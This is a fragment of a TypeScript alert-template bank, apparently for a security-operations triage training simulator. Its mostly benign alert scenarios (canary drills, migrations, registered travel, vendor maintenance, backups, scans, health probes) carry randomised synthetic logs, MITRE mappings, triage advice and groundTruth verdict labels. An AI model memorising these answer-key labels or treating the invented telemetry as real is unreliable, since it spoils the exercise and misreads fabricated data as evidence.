    mitreId: 'T1490', mitreName: 'Inhibit System Recovery', mitreTactic: 'Impact',
    groundTruth: 'True Positive',
    triageGuide: `Backup tampering before encryption is the best warning ransomware ever gives. The ${rr(20, 120)}-minute window is the incident-response gift: isolate the backup lane, kill the agent credential, and hunt the entry point NOW — the encryption stage has not started.`,
    why: `Ransomware operators kill backups first because that is what decides negotiation leverage. Catching the precursor stage turns an incident into an attempt.`,
    actions: ['Isolate the backup lane + revoke svc_backup credentials', 'Restore the 30-day retention + re-enable schedules', 'Hunt the source of the remote policy change (how was svc_backup used?)', 'Snapshot the backup indexes: they are now forensic evidence'],
    enrichment: enrichmentFor('malicious'),
    }
  }, { tierBand: 'L3_BASIC', estates: ['legacy_ot'] }),

  // ---------------- CROSS-ESTATE BENIGN TWINS ----------------
  mk('ben-purple-team-canary', 'Authorized Testing', 'IDS/IPS', 'Critical', 3, () => {
    return {
    type: 'Authorized Testing', source: 'IDS/IPS', severity: 'Critical',
    title: pick(['Purple-team canary detections firing as designed', 'Attack simulation wave (canary-tagged)', 'Adversary-emulation alerts matching the exercise plan', 'Purple-team drill detections in the queue', 'Simulated attack chain with the canary fingerprint']),
    description: `${rr(10, 80)} detection signatures fired across the estate in ${rr(30, 90)} minutes — the monthly purple-team exercise. Every alert carries the canary tag in the rule metadata, the attack chain matches the published emulation plan, and the exercise window is in the security calendar.`,
    srcIP: '192.0.2.77', dstIP: '10.0.2.55', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: 'monitoring-01', username: 'sec.canary',
    rawLog: `${logIp(-5400, 'ids sig=canary_wave alerts=' + rr(10, 80) + ' tag=purple-team window=calendar-locked plan=emulation-' + rr(2026, 2027))}\n${logIp(-5380, 'siem query=tag=purple-team alert_count=' + rr(10, 80) + ' analyst_response_expected=true')}`,
    mitreId: 'T1190', mitreName: 'Exploit Public-Facing Application', mitreTactic: 'Initial Access',
    groundTruth: 'Benign True Positive',
    triageGuide: `Attack-shaped telemetry with a canary tag is the exercise doing its job — verify the tag against the rule metadata (tags can be forged; the calendar cross-check cannot), confirm the chain matches the plan, then let it flow: response to canary waves is itself the drill.`,
    why: `Purple-team waves train the exact reflexes the real wave will demand. The tag + calendar is the honest separation; untagged attack traffic inside the window is the hunt.`,
    actions: ['Verify canary tag + calendar + plan match', 'Close as benign-true-positive (drill); log response times to the drill report', 'File the untagged-alert check as the drill\'s standing rule'],
    enrichment: enrichmentFor('clean'),
    }
  }, { tierBand: 'L1', estates: undefined }),
  mk('ben-analytics-migration-s3', 'Data Transfer', 'CSPM', 'High', 3, () => {
    return {
    type: 'Data Transfer', source: 'CSPM', severity: 'High',
    title: pick(['Analytics S3 migration bulk copy under the data CR', 'Large storage migration inside the approved window', 'Data-lake move: bulk transfer with policy exception', 'Storage migration burst (CR-covered)', 'One-time bucket copy for the analytics re-platform']),
    description: `${rr(500, 20000)} objects copied between storage buckets (${rr(200, 4000)}GB) — the analytics re-platform migration. CR-${rr(4000, 9000)} covers the window, the copy runs under the migration service principal, and the egress matches the object count exactly.`,
    srcIP: '10.0.3.100', dstIP: '10.0.1.22', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: 'etl-node-04', username: 'svc_etl_analytics',
    rawLog: `${logIp(-7200, 'cspm finding=bulk_transfer objects=' + rr(500, 20000) + ' bytes=' + rr(200, 4000) + 'GB by=svc_etl_analytics cr=CR-' + rr(4000, 9000) + ' window=approved')}\n${logIp(-7180, 'storage event=copy src=prod-tenant-dst dst=data-lake-principal=svc_etl_analytics rate=' + rr(50, 500) + '/s integrity=checksummed')}`,
    mitreId: 'T1567.002', mitreName: 'Exfiltration Over Alternative Protocol: Exfiltration to Cloud Storage', mitreTactic: 'Exfiltration',
    groundTruth: 'Benign True Positive',
    triageGuide: `Bulk data movement is exfiltration-shaped by definition. The three checks: CR window, service principal (not a human), checksummed integrity trail. All three = migration; any missing = hunt.`,
    why: `The biggest data movements in any cloud are migrations. The CR + checksums make them provable — that is what separates the copy from the theft.`,
    actions: ['Verify CR + principal + checksum trail', 'Close as benign-true-positive with the migration reference', 'Confirm the destination bucket policy stayed private post-copy'],
    enrichment: enrichmentFor('clean'),
    }
  }, { tierBand: 'L1', estates: undefined }),
  mk('ben-travel-vpn-registered', 'Impossible Travel', 'IAM', 'High', 3, (ctx) => {
    const victimUser = ctx?.user ?? pick(['founder1', 'l.novak', 'region.it4'])
    return {
    type: 'Impossible Travel', source: 'IAM', severity: 'High',
    title: pick(['Impossible-travel pair on a registered trip', 'Travel-flagged sign-ins matching the travel register', 'Geo-hopping pair listed in the OOO calendar', 'Cross-continent sign-ins with the travel record on file', 'Flight-speed pair explained by the itinerary']),
    description: `Sign-ins from two continents ${rr(3, 9)} hours apart for ${victimUser} — ${pick(['Singapore then Frankfurt', 'Chicago then Amsterdam', 'Dubai then London'])}. The travel register lists this exact trip (Slack thread + OOO calendar entry filed 3 days ago), and the device IDs match the same laptop on both hops.`,
    srcIP: '104.248.12.66', dstIP: '10.0.1.15', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: 'sso-gateway-01', username: victimUser,
    rawLog: `${logIp(-28800, 'idp event=signin user=' + victimUser + ' geo=Singapore device=dev-mbp-12 ip=203[.]0[.]113[.]45 mfa=ok')}\n${logIp(0, 'idp event=signin user=' + victimUser + ' geo=Frankfurt device=dev-mbp-12 ip=104[.]248[.]12[.]66 mfa=ok hours_since_last=' + rr(3, 9))}\n${logIp(60, 'hr travel_register trip=on_file filed=3d_ago device_serial=match')}`,
    mitreId: 'T1078', mitreName: 'Valid Accounts', mitreTactic: 'Initial Access',
    groundTruth: 'Benign True Positive',
    triageGuide: `Impossible travel is only impossible without an airplane ticket. Verify the travel register + the SAME device ID on both hops — a stolen session replays from a different device fingerprint. Two checks, one minute.`,
    why: `The rule fires on geometry, not intent. The register + device continuity converts the geometry into a booked flight — this is the discipline that keeps the travel rule trusted.`,
    actions: ['Verify travel register + device-ID continuity', 'Close as benign-true-positive citing the register entry', 'Note the device-ID continuity in the closure evidence'],
    enrichment: enrichmentFor('clean'),
    }
  }, { tierBand: 'L1', estates: undefined }),
  mk('ben-helpdesk-reset-verified', 'Account Manipulation', 'IAM', 'High', 3, () => {
    const victimUser = 'm.kowalski'
    return {
    type: 'Account Manipulation', source: 'IAM', severity: 'High',
    title: pick(['Verified helpdesk MFA reset with callback completed', 'Reset ticket passing all three verification checks', 'MFA reset with callback + manager approval', 'Legitimate VIP reset flow (verified)', 'Reset completed with full identity checks']),
    description: `Helpdesk completed an MFA reset for ${victimUser}: caller passed employee-ID + manager identity + last-login location checks, and the mandatory CALLBACK to the registered number succeeded before the reset was applied. The ticket shows all three verification steps with timestamps.`,
    srcIP: '10.0.1.15', dstIP: '10.0.1.15', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: 'sso-gateway-01', username: victimUser,
    rawLog: `${logIp(-3600, 'itsm ticket=RESET-' + rr(10000, 99999) + ' target=' + victimUser + ' checks=employee_id,manager,last_login pass=3_of_3 callback=completed')}\n${logIp(-3540, 'idp event=mfa_reset by=helpdesk.t2 target=' + victimUser + ' callback_verified=true manager_noted=true')}`,
    mitreId: 'T1098', mitreName: 'Account Manipulation', mitreTactic: 'Persistence',
    groundTruth: 'Benign True Positive',
    triageGuide: `This is what the GOOD reset looks like: three checks + a completed callback. Verify the callback timestamp precedes the reset (order matters — callback after reset is the social-engineering pattern), then close.`,
    why: `The contrast template: every check passed, in the right order. Analysts who see the good flow weekly recognize the bad flow in seconds.`,
    actions: ['Verify 3/3 checks + callback-before-reset ordering', 'Close as benign-true-positive citing the ticket', 'Keep the 3-of-3 verification record attached for audit'],
    enrichment: enrichmentFor('clean'),
    }
  }, { tierBand: 'L1', estates: undefined }),
  mk('ben-ot-vendor-window', 'Remote Access', 'Firewall', 'High', 3, () => {
    return {
    type: 'Remote Access', source: 'Firewall', severity: 'High',
    title: pick(['Vendor RDP inside the ticketed maintenance window', 'OT vendor session on the plant VLAN (scheduled)', 'Remote support matching the badge + ticket record', 'Vendor laptop on the plant network, window active', 'Maintenance-window access to the SCADA segment']),
    description: `A vendor laptop connected to the plant VLAN and opened ${rr(2, 9)} RDP sessions to scada-srv-01 inside the Tuesday maintenance window (badge event + ITSM ticket both on file, vendor rep pre-registered). Session times match the ticket's stated scope exactly.`,
    srcIP: '10.0.2.30', dstIP: '10.0.1.22', srcPort: eport(), dstPort: 3389, protocol: 'RDP',
    hostname: 'scada-srv-01', username: 'vendor.rep1',
    rawLog: `${logIp(-7200, 'badge event=vendor_entry vendor=vendor.rep1 window=Tue-10:00-12:00 escort=plant.sup3')}\n${logIp(-7140, 'ftw event=rdp_session src=10.0.2.30 dst=scada-srv-01 count=' + rr(2, 9) + ' ticket=CHG-' + rr(8000, 9999) + ' scope=match')}\n${logIp(-3600, 'badge event=vendor_exit badge=returned sessions_closed=true')}`,
    mitreId: 'T1078', mitreName: 'Valid Accounts', mitreTactic: 'Initial Access',
    groundTruth: 'Benign True Positive',
    triageGuide: `Vendor access to OT is the scariest benign thing in security. Verify badge-in + ticket + session-scope match (three records), then confirm the exit badge ended the session. Any session OUTSIDE the ticket window is the hunt.`,
    why: `OT estates run on vendor trust executed through paper: badge + ticket + escort. When all three align the access is by-design; when one is missing, the plant is exposed.`,
    actions: ['Verify badge + ticket + scope (three-record check)', 'Confirm sessions ended with the exit badge', 'Close as benign-true-positive citing the window'],
    enrichment: enrichmentFor('clean'),
    }
  }, { tierBand: 'L1', estates: ['legacy_ot'] }),
  mk('ben-backup-sweep-night', 'Backup Activity', 'EDR', 'Medium', 3, () => {
    return {
    type: 'Backup Activity', source: 'EDR', severity: 'Medium',
    title: pick(['Nightly backup sweep reading the file estate', 'Scheduled backup agent burst (22:00 window)', 'Mass file reads matching the backup schedule', 'Backup fleet reads with the archive signature', 'Nightly copy storm from the backup principal']),
    description: `${rr(20000, 900000)} file reads in ${rr(2, 6)} hours from backup agents across the estate — the nightly sweep. Initiated by svc_backup on schedule, read pattern matches the backup manifest, and all writes go to the backup store's dedup API (no external egress).`,
    srcIP: '10.0.1.15', dstIP: '10.0.2.55', srcPort: eport(), dstPort: 445, protocol: 'SMB',
    hostname: 'backup-srv-02', username: 'svc_backup',
    rawLog: `${logIp(-10800, 'edr fleet_file_reads=' + rr(20000, 900000) + ' principal=svc_backup window=22:00-02:00 manifest=match')}\n${logIp(-10780, 'backup event=sweep store=dedup_api external_egress=0 checksums=written schedule=nightly')}`,
    mitreId: 'T1005', mitreName: 'Data from Local System', mitreTactic: 'Collection',
    groundTruth: 'Benign True Positive',
    triageGuide: `Mass reads are collection-shaped until the schedule says otherwise. Verify the principal (svc_backup), the manifest match, and the zero-external-egress line. Any copy leaving the estate flips the verdict.`,
    why: `Backup traffic is the highest-volume read storm any estate produces. The manifest + egress checks are the whole triage — volume alone decides nothing.`,
    actions: ['Verify principal + manifest + zero external egress', 'Close as benign-true-positive (scheduled backup)', 'Spot-check one host\'s manifest entry against the store index'],
    enrichment: enrichmentFor('clean'),
    }
  }, { tierBand: 'L1', estates: undefined }),
  mk('ben-vuln-scan-authorized', 'Authorized Testing', 'IDS/IPS', 'High', 3, () => {
    return {
    type: 'Authorized Testing', source: 'IDS/IPS', severity: 'High',
    title: pick(['Authorised vulnerability scan from the security range', 'Nessus-family sweep matching the scan calendar', 'Authenticated vuln scan on schedule', 'Scanner sweep from the registered appliance', 'Vulnerability assessment traffic (approved)']),
    description: `${rr(500, 50000)} probe packets across ${rr(20, 2000)} ports from the vulnerability-management appliance (registered range, authenticated scan). The scan calendar lists tonight's window, and the fingerprint matches the appliance's plugin set.`,
    srcIP: '203.0.113.88', dstIP: '10.0.2.55', srcPort: eport(), dstPort: 443, protocol: 'TCP',
    hostname: 'monitoring-01', username: 'sec.canary',
    rawLog: `${logIp(-5400, 'ids event=scan src=203.0.113.88 range=registered_vm_appliance ports=' + rr(20, 2000) + ' packets=' + rr(500, 50000) + ' window=calendar')}\n${logIp(-5380, 'vm event=authenticated_scan appliance=nessus-family plugins=match credentials=vault-integrated targets=' + rr(20, 400))}`,
    mitreId: 'T1046', mitreName: 'Network Service Discovery', mitreTactic: 'Discovery',
    groundTruth: 'Benign True Positive',
    triageGuide: `Scanning from the registered VM appliance inside the calendar window is the program working. Verify the source range + appliance fingerprint + calendar; then silence the pair in the IDS during future windows (tuning note).`,
    why: `Authorised scans are the dress rehearsal of the recon you fear. Registering the range + calendaring the window is what keeps the SOC from crying wolf at 02:00.`,
    actions: ['Verify range + fingerprint + calendar', 'Add a tuning note: suppress this pair during listed windows', 'Close as benign-true-positive citing the scan record'],
    enrichment: enrichmentFor('scanner'),
    }
  }, { tierBand: 'L1', estates: undefined }),
  mk('fp-health-check-probe', 'Scanner Noise', 'API Gateway', 'Medium', 3, () => {
    return {
    type: 'Scanner Noise', source: 'API Gateway', severity: 'Medium',
    title: pick(['Health-check probe hitting the API every 30s', 'Load-balancer heartbeat traffic misclassified', 'Monitoring probe pattern on the API lane', 'Synthetic check flood from the uptime service', 'Known probe fingerprint (uptime bot)']),
    description: `${rr(2000, 20000)} identical HEAD /health requests at a 30-second cadence from the uptime-monitoring service — the synthetic check suite. The user-agent is the registered monitor, the payload never varies, and the cadence matches the uptime config exactly.`,
    srcIP: '10.0.3.100', dstIP: '10.0.2.10', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
    hostname: 'tenant-api-07', username: 'svc_monitor',
    rawLog: `${logIp(-7200, 'api-gw method=HEAD path=/health cadence=30s count=' + rr(2000, 20000) + ' ua=uptime-monitor-registered src=10.0.3.100')}\n${logIp(-7180, 'monitor event=synthetic_check suite=uptime variance=zero config_match=true')}`,
    mitreId: 'T1046', mitreName: 'Network Service Discovery', mitreTactic: 'Discovery',
    groundTruth: 'False Positive',
    triageGuide: `The detection rule flagged cadence, not intent. Verify the user-agent + source + cadence against the monitoring config (one match), then tune: exclude registered synthetic checks — but KEEP the same rule for unregistered sources.`,
    why: `Health-check telemetry is the most common FP family in API security. Closing it with a tuning note (not just a close) is the L1 habit that compounds.`,
    actions: ['Verify monitor registration + cadence config', 'Tune the rule: exclude registered synthetic sources only', 'Close as operational noise (tuning note) with the tuning note attached'],
    enrichment: enrichmentFor('clean'),
    }
  }, { tierBand: 'L1', estates: undefined }),
]

/** timestamped log line helper (matches the appsec bank's local shape) */
function logIp(offsetSec = 0, text = ''): string {
  return text ? `${logTs(offsetSec)} ${text}` : logTs(offsetSec)
}
